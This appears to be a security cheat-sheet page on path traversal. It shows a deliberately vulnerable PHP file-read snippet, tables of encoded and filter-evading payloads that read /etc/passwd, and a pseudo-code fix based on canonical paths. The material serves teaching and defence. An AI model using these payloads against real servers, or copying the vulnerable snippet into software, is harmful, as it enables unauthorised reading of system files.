# Path Traversal

--8<-- "components/legal-disclaimers.md:active"

## Core Concept

Manipulate file paths to navigate the web server's filesystem remotely.

```html
<!-- Intended request -->
<img src="/images?path=dog.png"/>

<!-- Vulnerable backend -->
<?= file_get_contents("/var/www/images/" . $_GET["path"]); ?>

<!-- Injected (resolves to /etc/passwd) -->
<img src="/images?path=../../../etc/passwd"/>
```

!!! note "Separators & Combinations"
    - **Unix / BSD / macOS**: `/`
    - **Windows**: `\` and `/`
    - All techniques below can be combined to bypass filters.

---

## Traversal Techniques

| Technique | Goal | Payload Example |
| :--- | :--- | :--- |
| **Absolute path** | Jump directly to the target file | `/etc/passwd` |
| **Relative path** | Climb up from the base directory | `../../../etc/passwd` |
| **Base path inclusion** | Prepend the expected base directory | `/var/www/images/../../../etc/passwd` |
| **Character doubling** | Bypass non-recursive `../` stripping (`..(../)/` → `../`) | `....//....//....//etc/passwd` |
| **Separator escaping** | Escape the `/` character | `..\/..\/..\/etc\/passwd` |
| **URL encoding (1x)** | Evade basic string filters | `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd` |
| **Double URL encoding (2x)** | Evade filters that decode once after checking | `%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd` |

### Extension Bypass

Falsify an extension check (e.g., requiring `.png`):

| Technique | Payload Example |
| :--- | :--- |
| **Null byte (`\0`)** | `../../../etc/passwd%00.png` |
| **GET parameter injection** | `../../../etc/passwd&format=png` |
| **Fragment (`#`)** | `../../../etc/passwd#.png` |

---

## Remediation

Resolve the **canonical path** and verify that it starts with the allowed base directory prefix.

```php
<?php
$baseDir = "/var/www/images";
$userInput = $_GET["filename"];

// Resolve user path to its canonical form
$userPath = resolvePath($userInput);

if ($userPath->getCanonicalPath()->startsWith($baseDir)) {
    // Safe code
}
```